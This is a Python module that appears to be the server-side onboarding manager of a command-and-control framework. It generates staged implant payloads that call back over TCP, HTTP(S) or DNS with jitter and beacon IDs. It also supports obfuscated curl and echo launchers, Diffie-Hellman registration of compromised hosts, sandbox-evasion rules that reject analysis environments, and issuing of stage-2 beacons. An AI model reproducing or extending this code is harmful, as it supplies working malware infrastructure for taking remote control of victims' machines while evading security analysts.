from __future__ import annotations

import base64
import hashlib
import hmac
import json
import re
import secrets
import time
from datetime import datetime
from pathlib import Path
from typing import Any

from .config_envelope import new_config_key, pack_config, packed_init, split_key
from .config_runtime import RUNTIME_CONFIG_SOURCE
from .crypto import open_seal, seal
from .file_store import new_id, now_iso
from .at_rest import read_encrypted_json, write_encrypted_json
from .onboarding_bootstrap import BOOTSTRAP_SOURCE
from .onboarding_store import OnboardingStore
from .onboarding_transports import get_onboarding_transport_source
from .payload_builder import _DH_GENERATOR, _DH_PRIME, PayloadBuilder
from .payload_target import PayloadTargetError, format_target, parse_callback_target, validate_public_url
from .payload_templates import PayloadTemplateError, PayloadTemplateManager
from .tls_manager import cert_fingerprint


class OnboardingError(Exception):
    pass


MAX_REGISTRATION_INSTANCES = 4294967295


class OnboardingManager:
    def __init__(self, runtime):
        self.runtime = runtime
        self.store = OnboardingStore(runtime.settings.data_dir)
        self.download_dir = runtime.settings.runtime_dir / "onboarding_downloads"
        self.download_dir.mkdir(parents=True, exist_ok=True)
        self._registered_tokens: set[str] | None = None

    # ---------------- rules / verifier plugins ----------------
    def _onboarding_plugins(self):
        modules = []
        for meta in self.runtime.plugins.list("server"):
            manifest = meta.get("manifest") or {}
            if not manifest.get("onboarding"):
                continue
            try:
                modules.append(self.runtime.plugins.load_module("server", meta["name"]))
            except Exception:
                continue
        return modules

    def _plugin_by_name(self, name: str):
        try:
            return self.runtime.plugins.load_module("server", name)
        except Exception:
            return None

    def _plugin_for_rule(self, rule: dict):
        return self._plugin_by_name(str(rule.get("plugin") or ""))

    def _default_rules(self):
        rules = []
        for module in self._onboarding_plugins():
            fn = getattr(module, "default_rules", None)
            if callable(fn):
                rules.extend(fn() or [])
        return rules

    def _evaluate_rules(self, rules, values, client_ip):
        checks = []
        values = values or {}
        for rule in rules or []:
            if not bool(rule.get("enabled", True)):
                continue
            module = self._plugin_for_rule(rule)
            if module is None or not callable(getattr(module, "evaluate", None)):
                checks.append({"id": rule.get("id", ""), "name": rule.get("name", ""), "plugin": rule.get("plugin", ""), "passed": False, "detail": "校验插件不可用"})
                continue
            plugin_name = str(rule.get("plugin") or "")
            if plugin_name != "onboard_ip" and (plugin_name not in values or values.get(plugin_name) is None):
                checks.append({"id": rule.get("id", ""), "name": rule.get("name", ""), "plugin": plugin_name, "passed": False, "detail": "缺少对应的探针结果"})
                continue
            value = client_ip if plugin_name == "onboard_ip" else values.get(plugin_name)
            try:
                checks.append(module.evaluate(rule, value, client_ip))
            except Exception as exc:
                checks.append({"id": rule.get("id", ""), "name": rule.get("name", ""), "plugin": plugin_name, "passed": False, "detail": str(exc)})
        return {"ok": all(item.get("passed") for item in checks), "checks": checks}

    def _probe_code_for_rules(self, rules):
        snippets = []
        probes = {}
        seen_functions = set()
        for rule in rules or []:
            if not bool(rule.get("enabled", True)):
                continue
            plugin_name = str(rule.get("plugin") or "")
            if not plugin_name or plugin_name == "onboard_ip" or plugin_name in seen_functions:
                continue
            module = self._plugin_by_name(plugin_name)
            if module is None:
                continue
            fn = getattr(module, "probe_code", None)
            code = fn() if callable(fn) else ""
            function_name = str(getattr(module, "PROBE_FUNCTION", "") or "")
            if not code or not function_name:
                continue
            seen_functions.add(plugin_name)
            snippets.append(str(code))
            probes["probe_" + secrets.token_hex(8)] = plugin_name
        if not probes:
            return {"code": "def __run_validation_probes():\n    return {}\n", "probes": {}}
        calls = []
        for temp_id, plugin_name in probes.items():
            module = self._plugin_by_name(plugin_name)
            function_name = str(getattr(module, "PROBE_FUNCTION", "") or "")
            if function_name:
                calls.append(f"    try:\n        results[{temp_id!r}] = {{\"ok\": True, \"value\": {function_name}()}}\n    except Exception as exc:\n        results[{temp_id!r}] = {{\"ok\": False, \"error\": str(exc)}}")
        wrapper = "\n\ndef __run_validation_probes():\n    results = {}\n" + "\n".join(calls) + "\n    return results\n"
        combined = "\n\n".join(snippets) + wrapper
        combined = self.runtime.pipeline.prepare(combined, "plugin", filename="<validation-probe>").source
        return {"code": combined, "probes": probes}

    @staticmethod
    def _normalize_rule(rule: dict) -> dict:
        item = dict(rule or {})
        plugin = str(item.get("plugin") or "")
        old_type = str(item.get("type") or "")
        allow_pattern = str(item.get("allow_pattern") or "")
        deny_pattern = str(item.get("deny_pattern") or "")
        if not plugin and old_type:
            if old_type.startswith("ip_"):
                plugin = "onboard_ip"
            elif old_type.startswith("path_"):
                plugin = "onboard_path"
            elif old_type.startswith("fact_"):
                fact = str(item.get("fact") or "")
                plugin = {"cpu_count": "onboard_cpu", "memory_mb": "onboard_memory", "uptime_seconds": "onboard_uptime"}.get(fact, "onboard_cpu")
            elif old_type.startswith("env_"):
                plugin = "onboard_env"
        if old_type and not allow_pattern and not deny_pattern:
            pattern = str(item.get("pattern") or "")
            if old_type.endswith("_allow"):
                allow_pattern = pattern
            elif old_type.endswith("_deny"):
                deny_pattern = pattern
        for label, pattern in (("allow_pattern", allow_pattern), ("deny_pattern", deny_pattern)):
            if len(pattern) > 2048:
                raise OnboardingError(f"{label} is too long")
            if pattern:
                try:
                    re.compile(pattern)
                except re.error as exc:
                    raise OnboardingError(f"invalid {label}: {exc}") from exc
        normalized = {
            "id": str(item.get("id") or ""),
            "name": str(item.get("name") or ""),
            "plugin": plugin,
            "allow_pattern": allow_pattern,
            "deny_pattern": deny_pattern,
            "enabled": bool(item.get("enabled", True)),
        }
        threshold_value = item.get("threshold_value", item.get("min_value", item.get("value", None)))
        if threshold_value not in (None, ""):
            operator = str(item.get("threshold_operator") or ">=")
            if operator not in {">=", "<=", ">", "<", "==", "!="}:
                raise OnboardingError("invalid threshold_operator")
            normalized["threshold_value"] = threshold_value
            normalized["threshold_operator"] = operator
        if normalized["id"] == "path_deny_common_sandbox" and "\x08" in normalized["deny_pattern"]:
            normalized["deny_pattern"] = r"(?i)/(sandbox|sample|analysis|malware|sandboxie|wine/drive_c/users/)(?:/|$)"
        return normalized

    def _rules(self) -> list[dict]:
        data = self.store.load()
        if int(data.get("rules_schema", 0)) != 4:
            data["rules"] = [self._normalize_rule(item) for item in self._default_rules()]
            data["rules_schema"] = 4
            data["rules_initialized"] = True
            self.store.save(data)
        raw_rules = [item for item in list(data.get("rules") or []) if item.get("id") != "ip_deny_empty"]
        rules = [self._normalize_rule(item) for item in raw_rules]
        if rules != raw_rules:
            data["rules"] = rules
            self.store.save(data)
        return rules

    def list_rules(self) -> list[dict]:
        return self._rules()

    def add_rule(self, rule: dict) -> dict:
        rules = self._rules()
        item = self._normalize_rule(rule)
        item["id"] = str(item.get("id") or new_id("rule_"))
        if any(existing.get("id") == item["id"] for existing in rules):
            raise OnboardingError("rule id already exists")
        rules.append(item)
        self.store.update(lambda data: data.update({"rules": rules, "rules_initialized": True}))
        return item

    def update_rule(self, rule_id: str, rule: dict) -> dict:
        rules = self._rules()
        for index, item in enumerate(rules):
            if item.get("id") == rule_id:
                merged = self._normalize_rule({**item, **rule, "id": rule_id})
                rules[index] = merged
                self.store.update(lambda data: data.update({"rules": rules, "rules_initialized": True}))
                return merged
        raise OnboardingError("rule not found")

    def delete_rule(self, rule_id: str) -> dict:
        rules = self._rules()
        remaining = [item for item in rules if item.get("id") != rule_id]
        if len(remaining) == len(rules):
            raise OnboardingError("rule not found")
        self.store.update(lambda data: data.update({"rules": remaining, "rules_initialized": True}))
        return {"deleted": rule_id, "count": len(remaining)}

    def list_registrations(self, include_secrets: bool = True) -> list[dict]:
        data = self.store.load()
        hidden = {"deployment_token_hash", "one_time_token_hash", "dh_private"}
        if not include_secrets:
            hidden |= {"registration_id", "instance_token", "client_pub", "probes", "beacon_id", "client_ip"}
        items = []
        for key in ("registrations", "one_time"):
            for item in (data.get(key) or {}).values():
                if isinstance(item, dict):
                    items.append({k: v for k, v in item.items() if k not in hidden})
        items.sort(key=lambda item: item.get("created_at", ""), reverse=True)
        return items

    # ---------------- bootstrap download records ----------------
    def _write_download(self, token: str, source: str, kind: str, methods: dict | None = None, expires_at: float = 0) -> None:
        record = {
            "id": new_id("pl_") if False else token,
            "token": token,
            "name": "注册载荷" if kind == "registration" else "一次性载荷",
            "payload_type": kind,
            "expires_at": expires_at,
            "revoked": False,
            "_normal_launcher": source,
            "launcher_hash": hashlib.sha256(source.encode("utf-8")).hexdigest(),
            "download_url": f"{self.runtime.data_plane.base_url}/p/{token}",
            "methods": methods or {},
        }
        try:
            self.download_dir.chmod(0o700)
        except OSError:
            pass
        path = self.download_dir / f"{token}.json"
        write_encrypted_json(path, self.runtime.settings.data_dir, {"record": record, "source": source})

    def has_deployment(self, deployment_id: str) -> bool:
        return bool((self.store.load().get("deployments") or {}).get(str(deployment_id)))

    def _find_deployment(self, identifier: str) -> dict | None:
        identifier = str(identifier or "")
        deployments = self.store.load().get("deployments") or {}
        if identifier in deployments:
            return dict(deployments[identifier])
        for record in deployments.values():
            if isinstance(record, dict) and str(record.get("download_token") or "") == identifier:
                return dict(record)
        return None

    def _deployment_tokens(self, deployment: dict) -> list[str]:
        tokens = []
        download_token = str(deployment.get("download_token") or "")
        if download_token:
            tokens.append(download_token)
        deployment_id = str(deployment.get("deployment_id") or deployment.get("id") or "")
        for token, record in list(self.runtime.active_payloads.items()):
            if str(record.get("id") or "") == deployment_id or str(record.get("deployment_id") or "") == deployment_id:
                if token not in tokens:
                    tokens.append(token)
        return tokens

    def _cleanup_download_files(self, deployment: dict, keep_tokens: set[str] | None = None) -> None:
        keep_tokens = keep_tokens or set()
        deployment_id = str(deployment.get("deployment_id") or deployment.get("id") or "")
        for token in self._deployment_tokens(deployment):
            if token in keep_tokens:
                continue
            self.runtime.active_payloads.pop(token, None)
            for path in (
                self.runtime.settings.runtime_dir / "active_payloads" / f"{token}.json",
                self.download_dir / f"{token}.json",
            ):
                try:
                    path.unlink(missing_ok=True)
                except OSError:
                    pass
        for token, record in list(self.runtime.active_payloads.items()):
            if str(record.get("id") or "") == deployment_id and token not in keep_tokens:
                self.runtime.active_payloads.pop(token, None)

    def _sync_download_file(self, token: str, *, expires_at=None, revoked=None) -> None:
        path = self.download_dir / f"{token}.json"
        if not path.exists():
            return
        try:
            data = read_encrypted_json(path, self.runtime.settings.data_dir) or {}
            record = data.setdefault("record", {})
            if expires_at is not None:
                record["expires_at"] = expires_at
            if revoked is not None:
                record["revoked"] = bool(revoked)
            write_encrypted_json(path, self.runtime.settings.data_dir, data)
        except Exception:
            pass

    def update_payload_expiry(self, identifier: str, expires_at: float) -> dict | None:
        deployment = self._find_deployment(identifier)
        if not deployment:
            return None
        deployment_id = str(deployment.get("deployment_id") or deployment.get("id") or "")
        token = str(deployment.get("download_token") or "")
        def update(stored):
            item = (stored.get("deployments") or {}).get(deployment_id)
            if item:
                item["expires_at"] = expires_at
        self.store.update(update)
        deployment["expires_at"] = expires_at
        if token:
            self._sync_download_file(token, expires_at=expires_at, revoked=False)
        for active_token, record in list(self.runtime.active_payloads.items()):
            if str(record.get("id") or "") == deployment_id or str(record.get("deployment_id") or "") == deployment_id:
                record["expires_at"] = expires_at
                record["revoked"] = False
                self.runtime.active_payloads[active_token] = record
                try:
                    self.runtime._persist_active_payload(active_token, record, str(record.get("_normal_launcher") or ""))
                except Exception:
                    pass
        return deployment

    def revoke_deployment(self, identifier: str) -> dict | None:
        deployment = self._find_deployment(identifier)
        if not deployment:
            return None
        deployment_id = str(deployment.get("deployment_id") or deployment.get("id") or "")
        tokens = self._deployment_tokens(deployment)
        def update(stored):
            item = (stored.get("deployments") or {}).get(deployment_id)
            if item:
                item["revoked"] = True
                item["revoked_at"] = now_iso()
                item["download_token"] = ""
        self.store.update(update)
        for token in tokens:
            self._sync_download_file(token, revoked=True)
        self._cleanup_download_files(deployment)
        self._registered_tokens = None
        return {"deployment_id": deployment_id, "revoked": True, "removed_tokens": tokens}

    def rotate_payload(self, deployment_id: str) -> dict:
        data = self.store.load()
        raw = (data.get("deployments") or {}).get(str(deployment_id))
        if not isinstance(raw, dict):
            raise OnboardingError("onboarding deployment not found")
        deployment = dict(raw)
        old_tokens = self._deployment_tokens(deployment)
        mode = str(deployment.get("mode") or "registration")
        kind = "registration" if mode == "registration" else "one_time" if mode == "one_time" else "fork"
        protocol = str(deployment.get("stage2_protocol") or "tcp").lower()
        connect_host = str(deployment.get("connect_host") or "")
        host = str(deployment.get("stage2_host") or connect_host or "127.0.0.1")
        port = int(deployment.get("stage2_port") or deployment.get("connect_port") or 0)
        connect_path = str(deployment.get("connect_path") or "")
        template_id = str(deployment.get("python_template_id") or "")
        templates = getattr(self.runtime, "payload_templates", None) or PayloadTemplateManager(self.runtime)
        template = templates.resolve(template_id or templates.default_id())
        profile = str(template.get("profile") or "py3_modern")
        callback_target = format_target(host, port) if host and port else ""
        deployment_token = secrets.token_urlsafe(32)
        one_time_token = secrets.token_urlsafe(32) if mode in {"one_time", "fork"} else ""
        one_time_id = new_id("fork_") if mode == "fork" else new_id("onetime_") if mode == "one_time" else ""
        dh_private = secrets.randbelow(_DH_PRIME - 3) + 2
        dh_server_pub = pow(_DH_GENERATOR, dh_private, _DH_PRIME)
        options = deployment.get("stage2_options") or {}
        dns_domain = str(deployment.get("dns_domain") or "")
        if not dns_domain and protocol == "dns" and connect_host and not re.fullmatch(r"[0-9.]+", connect_host):
            dns_domain = connect_host
        config = {
            "mode": mode,
            "key_id": one_time_id if mode in {"one_time", "fork"} else deployment_id,
            "beacon_id": one_time_id,
            "protocol": protocol,
            "host": host,
            "port": port,
            "dh_prime": str(_DH_PRIME),
            "dh_generator": _DH_GENERATOR,
            "dh_server_pub": str(dh_server_pub),
            "dns_domain": dns_domain,
            "dns_resolver": str(deployment.get("dns_resolver") or options.get("dns_resolver") or ""),
            "dns_resolver_port": int(deployment.get("dns_resolver_port") or options.get("dns_resolver_port") or 53),
            "python_template_id": str(template.get("id") or ""),
            "python_profile": profile,
            "python_template_name": str(template.get("name") or ""),
            "callback_target": callback_target,
        }
        if connect_path:
            config["http_path"] = connect_path
        if mode in {"one_time", "fork"}:
            config["one_time_id"] = one_time_id
            config["one_time_token"] = one_time_token
        else:
            config["deployment_id"] = deployment_id
            config["deployment_token"] = deployment_token
        if protocol == "https":
            config_dir = self.runtime.settings.config_dir
            ca_path = config_dir / "ca.crt"
            cert_path = config_dir / "server.crt"
            trust_path = ca_path if ca_path.exists() else cert_path
            if trust_path.exists():
                config["tls_ca_pem"] = trust_path.read_text(encoding="utf-8")
            if cert_path.exists():
                try:
                    config["tls_pin_sha256"] = cert_fingerprint(cert_path)
                except Exception:
                    pass
        source = self._bootstrap_source(config, template_id=str(template.get("id") or ""))
        launcher = self._launcher(source)
        launcher_hash = hashlib.sha256(launcher.encode("utf-8")).hexdigest()
        download_token = secrets.token_urlsafe(24)
        download_url = f"{self.runtime.data_plane.base_url}/p/{download_token}"
        builder = PayloadBuilder(self.runtime)
        ca_pem = builder._download_ca_pem(download_url)
        methods = builder._base_methods(launcher, download_url, profile=profile, ca_pem=ca_pem)
        transient = {
            "id": deployment_id,
            "deployment_id": deployment_id,
            "token": download_token,
            "name": str(deployment.get("name") or "注册载荷"),
            "payload_type": kind,
            "listener_id": str(deployment.get("stage2_listener_id") or ""),
            "protocol": protocol,
            "host": host,
            "port": port,
            "download_url": download_url,
            "size": len(launcher.encode("utf-8")),
            "launcher_hash": launcher_hash,
            "expires_at": float(deployment.get("expires_at") or 0),
            "revoked": False,
            "settings": deployment.get("settings") or {},
            "python_template_id": str(template.get("id") or ""),
            "python_template_name": str(template.get("name") or ""),
            "python_profile": profile,
            "callback_target": callback_target,
            "methods": methods,
            "obfuscated_methods": {"direct_echo": False, "short_downloader": False, "curl": False},
            "obfuscated": False,
            "_source": source,
            "_normal_launcher": launcher,
            "_obfuscated_launcher": "",
            "_direct_echo_launcher": "",
        }
        if connect_path:
            transient["http_path"] = connect_path
        def update(stored):
            item = (stored.get("deployments") or {}).get(deployment_id)
            if not item:
                return
            item.update({
                "deployment_token_hash": hashlib.sha256(deployment_token.encode()).hexdigest(),
                "one_time_token_hash": hashlib.sha256(one_time_token.encode()).hexdigest() if one_time_token else "",
                "one_time_id": one_time_id,
                "key_id": one_time_id if mode in {"one_time", "fork"} else deployment_id,
                "download_token": download_token,
                "download_url": download_url,
                "dh_prime": str(_DH_PRIME),
                "dh_generator": _DH_GENERATOR,
                "dh_private": str(dh_private),
                "dh_server_pub": str(dh_server_pub),
                "stage2_options": options,
                "dns_domain": dns_domain,
                "revoked": False,
            })
            if mode in {"one_time", "fork"}:
                item["used_instances"] = 0
                item.pop("one_time_consumed_at", None)
                item.pop("one_time_consumed_nonce", None)
        self.store.update(update)
        self._cleanup_download_files(deployment, keep_tokens={download_token})
        self.runtime.active_payloads[download_token] = transient
        try:
            self.runtime._persist_active_payload(download_token, transient, launcher)
        except Exception:
            pass
        self._write_download(download_token, launcher, kind, methods=methods, expires_at=float(deployment.get("expires_at") or 0))
        result = PayloadBuilder.public(transient)
        result["download_url"] = download_url
        result["requires_redownload"] = True
        self.runtime.store.event("payload.rotated", {"payload_id": deployment_id, "beacon_id": ""})
        return result

    def _bootstrap_source(self, config: dict, template_id: str | None = None) -> str:
        templates = getattr(self.runtime, "payload_templates", None) or PayloadTemplateManager(self.runtime)
        try:
            template = templates.resolve(template_id or config.get("python_template_id") or templates.default_id())
        except PayloadTemplateError as exc:
            raise OnboardingError(str(exc)) from exc
        config_key = new_config_key()
        config_blob = pack_config(config, config_key, b"cfg-onboard")
        config_init = packed_init(config_blob, split_key(config_key), b"cfg-onboard")
        try:
            source = templates.compose_registration(template, str(config.get("protocol", "tcp")), config_init)
        except PayloadTemplateError as exc:
            raise OnboardingError(str(exc)) from exc
        return self.runtime.pipeline.prepare(source, "payload", filename="<registration-bootstrap>").source

    @staticmethod
    def _launcher(source: str) -> str:
        return PayloadBuilder._normal_launcher(source)

    def _listener(self, listener_id: str) -> dict:
        listener = self.runtime.listeners.get(listener_id)
        if listener.get("status") not in {"listening", "starting"}:
            raise OnboardingError("onboarding listener is not listening")
        return listener

    def _create_download(self, *, kind: str, stage2_listener_id: str, name: str,
                         max_instances: int, settings: dict, mode: str = "registration",
                         ttl_seconds: int = 0, public_host: str = "",
                         public_port: int | str | None = None,
                         template_id: str | None = None,
                         protocol_override: str | None = None,
                         public_base: str = "", require_data_plane: bool = True) -> dict:
        if require_data_plane:
            self.runtime.data_plane.ensure_ready()
        stage2 = self._listener(stage2_listener_id)
        templates = getattr(self.runtime, "payload_templates", None) or PayloadTemplateManager(self.runtime)
        try:
            template = templates.resolve(template_id or templates.default_id())
        except PayloadTemplateError as exc:
            raise OnboardingError(str(exc)) from exc
        profile = str(template.get("profile") or "py3_modern")
        base_protocol = str(stage2.get("protocol") or "tcp").lower()
        base_port = int(stage2["port"])
        try:
            callback = parse_callback_target(
                str(public_host or ""),
                public_port,
                default_protocol=str(protocol_override or base_protocol),
                default_port=base_port,
            )
        except PayloadTargetError as exc:
            raise OnboardingError(str(exc)) from exc
        resolved_protocol = str(callback.get("protocol") or base_protocol).lower()
        connect_host = str(callback.get("host") or "")
        resolved_host = connect_host or str(stage2.get("public_host") or stage2.get("host") or "127.0.0.1")
        resolved_port = int(callback.get("port") or base_port)
        connect_path = str(callback.get("path") or "")
        if connect_path and resolved_protocol not in {"http", "https"}:
            raise OnboardingError("callback URL paths are only supported for http/https protocols")
        deployment_id = new_id("dep_")
        deployment_token = secrets.token_urlsafe(32)
        dh_private = secrets.randbelow(_DH_PRIME - 3) + 2
        dh_server_pub = pow(_DH_GENERATOR, dh_private, _DH_PRIME)
        one_time_id = new_id("fork_") if kind == "fork" else new_id("onetime_") if kind == "one_time" else ""
        one_time_token = secrets.token_urlsafe(32) if kind in {"one_time", "fork"} else ""
        try:
            ttl_value = int(ttl_seconds or 0)
        except (TypeError, ValueError):
            ttl_value = 0
        expires_at = 0 if ttl_value <= 0 else time.time() + max(30, ttl_value)
        mode = "fork" if kind == "fork" else "one_time" if kind == "one_time" else "registration"
        stage2_options = stage2.get("options") or {}
        dns_domain = str(
            (connect_host if connect_host and resolved_protocol == "dns" and not re.fullmatch(r"[0-9.]+", connect_host) else "")
            or stage2_options.get("dns_domain")
            or stage2.get("dns_domain")
            or ""
        )
        callback_target = format_target(resolved_host, resolved_port) if resolved_host and resolved_port else ""
        record = {
            "id": deployment_id,
            "deployment_id": deployment_id,
            "key_id": one_time_id if mode in {"one_time", "fork"} else deployment_id,
            "one_time_id": one_time_id,
            "mode": mode,
            "name": name,
            "created_at": now_iso(),
            "deployment_token_hash": hashlib.sha256(deployment_token.encode()).hexdigest(),
            "one_time_token_hash": hashlib.sha256(one_time_token.encode()).hexdigest() if one_time_token else "",
            "used_instances": 0,
            "max_instances": max(1, min(MAX_REGISTRATION_INSTANCES, int(max_instances if max_instances is not None else 3))),
            "expires_at": expires_at,
            "revoked": False,
            "stage2_listener_id": stage2_listener_id,
            "stage2_protocol": resolved_protocol,
            "stage2_host": resolved_host,
            "connect_host": connect_host,
            "connect_port": resolved_port,
            "connect_path": connect_path,
            "stage2_port": resolved_port,
            "stage2_options": dict(stage2_options),
            "callback_target": callback_target,
            "dns_domain": dns_domain,
            "dns_resolver": str(stage2_options.get("dns_resolver") or ""),
            "dns_resolver_port": int(stage2_options.get("dns_resolver_port") or 53),
            "python_template_id": str(template.get("id") or ""),
            "python_template_name": str(template.get("name") or ""),
            "python_profile": profile,
            "dh_prime": str(_DH_PRIME),
            "dh_generator": _DH_GENERATOR,
            "dh_private": str(dh_private),
            "dh_server_pub": str(dh_server_pub),
            "settings": settings,
        }
        config = {
            "mode": mode,
            "key_id": one_time_id if mode in {"one_time", "fork"} else deployment_id,
            "beacon_id": one_time_id,
            "protocol": resolved_protocol,
            "host": resolved_host,
            "port": resolved_port,
            "dh_prime": str(_DH_PRIME),
            "dh_generator": _DH_GENERATOR,
            "dh_server_pub": str(dh_server_pub),
            "dns_domain": dns_domain,
            "dns_resolver": str(stage2_options.get("dns_resolver") or ""),
            "dns_resolver_port": int(stage2_options.get("dns_resolver_port") or 53),
            "python_template_id": str(template.get("id") or ""),
            "python_profile": profile,
            "python_template_name": str(template.get("name") or ""),
            "callback_target": callback_target,
        }
        if connect_path:
            config["http_path"] = connect_path
        if mode in {"one_time", "fork"}:
            config["one_time_id"] = one_time_id
            config["one_time_token"] = one_time_token
        else:
            config["deployment_id"] = deployment_id
            config["deployment_token"] = deployment_token
        if resolved_protocol == "https":
            config_dir = self.runtime.settings.config_dir
            ca_path = config_dir / "ca.crt"
            cert_path = config_dir / "server.crt"
            trust_path = ca_path if ca_path.exists() else cert_path
            if trust_path.exists():
                config["tls_ca_pem"] = trust_path.read_text(encoding="utf-8")
            if cert_path.exists():
                try:
                    config["tls_pin_sha256"] = cert_fingerprint(cert_path)
                except Exception:
                    pass
        source = self._bootstrap_source(config, template_id=str(template.get("id") or ""))
        launcher = self._launcher(source)
        launcher_hash = hashlib.sha256(launcher.encode("utf-8")).hexdigest()
        download_token = secrets.token_urlsafe(24)
        record["download_token"] = download_token
        raw_public_base = str(public_base or "").strip().rstrip("/")
        if raw_public_base:
            try:
                raw_public_base = validate_public_url(raw_public_base)
            except PayloadTargetError as exc:
                raise OnboardingError(str(exc)) from exc
        download_base = raw_public_base or self.runtime.data_plane.base_url.rstrip("/")
        record["download_url"] = f"{download_base}/p/{download_token}"
        builder = PayloadBuilder(self.runtime)
        ca_pem = builder._download_ca_pem(record["download_url"])
        methods = builder._base_methods(launcher, record["download_url"], profile=profile, ca_pem=ca_pem)
        obfuscated_methods = {"direct_echo": False, "short_downloader": False, "curl": False}
        # Keep the bootstrap as a transient active payload so the existing
        # payload.obfuscate action can regenerate any of the three methods.
        transient = {
            "id": deployment_id,
            "token": download_token,
            "name": name,
            "payload_type": kind,
            "listener_id": stage2_listener_id,
            "protocol": resolved_protocol,
            "host": resolved_host,
            "port": resolved_port,
            "download_url": record["download_url"],
            "size": len(launcher.encode("utf-8")),
            "launcher_hash": launcher_hash,
            "expires_at": expires_at,
            "revoked": False,
            "deployment_id": deployment_id,
            "settings": settings,
            "python_template_id": str(template.get("id") or ""),
            "python_template_name": str(template.get("name") or ""),
            "python_profile": profile,
            "callback_target": callback_target,
            "methods": dict(methods),
            "obfuscated_methods": dict(obfuscated_methods),
            "obfuscated": False,
            "_source": source,
            "_normal_launcher": launcher,
            "_obfuscated_launcher": "",
            "_direct_echo_launcher": "",
        }
        if connect_path:
            transient["http_path"] = connect_path
        self.runtime.active_payloads[download_token] = transient
        self._write_download(download_token, launcher, kind, methods=methods, expires_at=expires_at)
        self.store.update(lambda data: data.setdefault("deployments", {}).__setitem__(deployment_id, record))
        return {
            "ok": True,
            "payload_type": kind,
            "id": deployment_id,
            "name": name,
            "deployment_id": deployment_id,
            "beacon_id": one_time_id if kind == "one_time" else "",
            "protocol": resolved_protocol,
            "host": resolved_host,
            "port": resolved_port,
            "callback_target": callback_target,
            "python_template_id": str(template.get("id") or ""),
            "python_template_name": str(template.get("name") or ""),
            "python_profile": profile,
            "size": len(launcher.encode("utf-8")),
            "launcher_hash": launcher_hash,
            "download_url": record["download_url"],
            "methods": methods,
            "settings": settings,
            "obfuscated_methods": obfuscated_methods,
        }

    def generate_registration_payload(self, args: dict) -> dict:
        settings = {
            "fast_interval": float(args.get("fast_interval", 5)),
            "slow_interval": float(args.get("slow_interval", 30)),
            "finish_delay": float(args.get("finish_delay", 5)),
            "jitter": float(args.get("jitter", 0.2)),
            "max_concurrent_tasks": int(args.get("max_concurrent_tasks", 8)),
            "fallback_after_seconds": float(args.get("fallback_after_seconds", 300)),
        }
        try:
            max_instances = int(args.get("max_instances", 3))
        except (TypeError, ValueError) as exc:
            raise OnboardingError("max_instances must be a positive integer") from exc
        if max_instances < 1 or max_instances > MAX_REGISTRATION_INSTANCES:
            raise OnboardingError(f"max_instances must be between 1 and {MAX_REGISTRATION_INSTANCES}")
        return self._create_download(
            kind="registration",
            stage2_listener_id=str(args.get("listener_id", "")),
            name=str(args.get("name", "注册载荷")),
            max_instances=max_instances,
            settings=settings,
            ttl_seconds=int(args.get("ttl_seconds", 0) or 0),
            public_host=str(args.get("public_host") or args.get("host") or ""),
            public_port=args.get("public_port") or args.get("connect_port"),
            template_id=str(args.get("template_id") or args.get("python_template_id") or ""),
            public_base=str(args.get("public_url") or ""),
        )

    def generate_one_time_payload(self, args: dict) -> dict:
        settings = {
            "fast_interval": float(args.get("fast_interval", 5)),
            "slow_interval": float(args.get("slow_interval", 30)),
            "finish_delay": float(args.get("finish_delay", 5)),
            "jitter": float(args.get("jitter", 0.2)),
            "max_concurrent_tasks": int(args.get("max_concurrent_tasks", 8)),
            "fallback_after_seconds": float(args.get("fallback_after_seconds", 300)),
        }
        builder = PayloadBuilder(self.runtime)
        return builder.generate_onetime(
            listener_id=str(args.get("listener_id", "")),
            name=str(args.get("name", "一次性载荷")),
            public_url=args.get("public_url"),
            public_host_override=str(args.get("public_host") or args.get("host") or ""),
            public_port_override=args.get("public_port") or args.get("connect_port"),
            template_id=str(args.get("template_id") or args.get("python_template_id") or ""),
            fast_interval=settings["fast_interval"],
            slow_interval=settings["slow_interval"],
            finish_delay=settings["finish_delay"],
            jitter=settings["jitter"],
            max_concurrent_tasks=settings["max_concurrent_tasks"],
            initial_interval=float(args.get("initial_interval", settings["fast_interval"])),
            fallback_after_seconds=settings["fallback_after_seconds"],
            ttl_seconds=int(args.get("ttl_seconds", 0) or 0),
        )

    # ---------------- crypto / registration ----------------
    def _deployment_by_id(self, deployment_id: str) -> dict | None:
        return self.store.load().get("deployments", {}).get(deployment_id)

    def _deployment_by_one_time_id(self, one_time_id: str) -> dict | None:
        for record in (self.store.load().get("deployments") or {}).values():
            if isinstance(record, dict) and str(record.get("one_time_id", "")) == str(one_time_id):
                return record
        return None

    def _key(self, deployment: dict, client_pub: str) -> bytes:
        try:
            client_value = int(client_pub)
            prime = int(deployment["dh_prime"])
            if not 1 < client_value < prime - 1:
                raise ValueError("client public key out of range")
            shared = pow(client_value, int(deployment["dh_private"]), prime)
        except Exception as exc:
            raise OnboardingError(f"invalid client public key: {exc}")
        return hashlib.sha256(
            str(shared).encode("ascii") + b"reg-kx-v1" + str(deployment.get("key_id") or deployment["deployment_id"]).encode("utf-8")
        ).digest()

    def _seal_response(self, key: bytes, value: dict) -> dict:
        sealed = seal(key, json.dumps(value, ensure_ascii=False).encode("utf-8"), b"reg-out")
        return {"data": base64.b64encode(sealed).decode("ascii")}

    def _decrypt(self, key: bytes, encoded: str) -> dict:
        return json.loads(open_seal(key, base64.b64decode(encoded), b"reg-in").decode("utf-8"))

    def _issue_stage2(self, registration: dict, deployment: dict, client_ip: str) -> dict:
        builder = PayloadBuilder(self.runtime)
        settings = deployment.get("settings") or {}
        payload = builder.generate(
            listener_id=deployment["stage2_listener_id"],
            name=f"注册实例 {registration.get('registration_id', '')}",
            fast_interval=float(settings.get("fast_interval", 5)),
            slow_interval=float(settings.get("slow_interval", 30)),
            finish_delay=float(settings.get("finish_delay", 5)),
            jitter=float(settings.get("jitter", 0.2)),
            max_concurrent_tasks=int(settings.get("max_concurrent_tasks", 8)),
            fallback_after_seconds=float(settings.get("fallback_after_seconds", 300)),
            beacon_id=str(registration.get("beacon_id", "")),
            token=str(registration.get("instance_token", "")),
            public_host_override=str(deployment.get("stage2_host") or deployment.get("connect_host") or ""),
            public_port_override=deployment.get("stage2_port") or deployment.get("connect_port") or None,
            protocol_override=str(deployment.get("stage2_protocol") or ""),
            callback_path=str(deployment.get("connect_path") or ""),
            template_id=str(deployment.get("python_template_id") or ""),
        )
        record = self.runtime.active_payloads.get(payload["token"], {})
        record["_onboarding_instance"] = True
        self.runtime.active_payloads[payload["token"]] = record
        self.runtime._persist_active_payload(payload["token"], record, self.runtime.payload_sources.get(payload["id"], ""))
